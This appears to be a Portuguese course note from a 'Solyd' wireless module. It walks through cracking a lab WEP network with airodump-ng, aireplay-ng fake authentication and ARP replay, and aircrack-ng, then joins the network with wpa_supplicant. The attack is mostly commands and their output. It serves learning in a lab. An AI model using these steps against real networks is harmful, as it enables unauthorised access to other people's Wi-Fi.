---
tags: [curso, wireless, solyd, wep, fms, aircrack-ng]
tipo: curso
fonte: "Solyd"
---

# Invadindo uma rede WEP — FMS

Quebra da criptografia WEP com captura de um grande volume de IVs, fake authentication e ARP replay.

![[Pasted image 20261223183318.png]]

## Capturando pacotes

No laboratório, a rede `wifi-old` está no canal 1, com BSSID `F0:9F:C2:AA:19:29`:

```bash
sudo airodump-ng -c 1 -w wep wlan60
```

Isso grava a captura em `wep-01.cap`.

## Gerando tráfego

O WEP precisa de muitos IVs. O `aireplay-ng` associa o atacante ao AP (fake authentication) e reenvia respostas ARP para gerar tráfego novo:

```text
$ sudo aireplay-ng -1 0 -a F0:9F:C2:AA:19:29 wlan60
No source MAC (-h) specified. Using the device MAC (C2:69:52:21:5B:82)
18:46:08  Waiting for beacon frame (BSSID: F0:9F:C2:AA:19:29) on channel 1
18:46:08  Sending Authentication Request (Open System)
18:46:08  Authentication successful
18:46:08  Sending Association Request
18:46:08  Association successful :-) (AID: 1)
```

```bash
sudo aireplay-ng -3 -b F0:9F:C2:AA:19:29 wlan60
```

- `-1 0`: fake authentication (uma tentativa).
- `-3`: ARP replay.
- Deixe o `airodump-ng` rodando em outro terminal para gravar os IVs.

## Quebrando a chave

```text
$ aircrack-ng wep-01.cap
                         Aircrack-ng 1.7
                       KEY FOUND! [ <chave-WEP> ]
       Decrypted correctly: 100%
```

A captura `wep-01.cap` (~120 MB), os CSVs e a chave do laboratório não são versionados; ficam apenas no disco local do Kali (ver `.gitignore`).

## Se conectando

Arquivo `wep.conf` para o `wpa_supplicant`:

```ini
network={
    ssid="wifi-old"
    key_mgmt=NONE
    wep_key0=<chave-WEP>
    wep_tx_keyidx=0
}
```

```bash
sudo wpa_supplicant -D nl80211 -i wlan60 -c wep.conf
```

## Links relacionados

- [[Cursos/Solyd/Wireless/_index|Wireless — índice]]
- [[Cursos/Solyd/Wireless/Introdução|Introdução ao Wireless]]
- [[Wifite]]
- [[Manipulando interface Wireless]]
- [[Laboratório]]
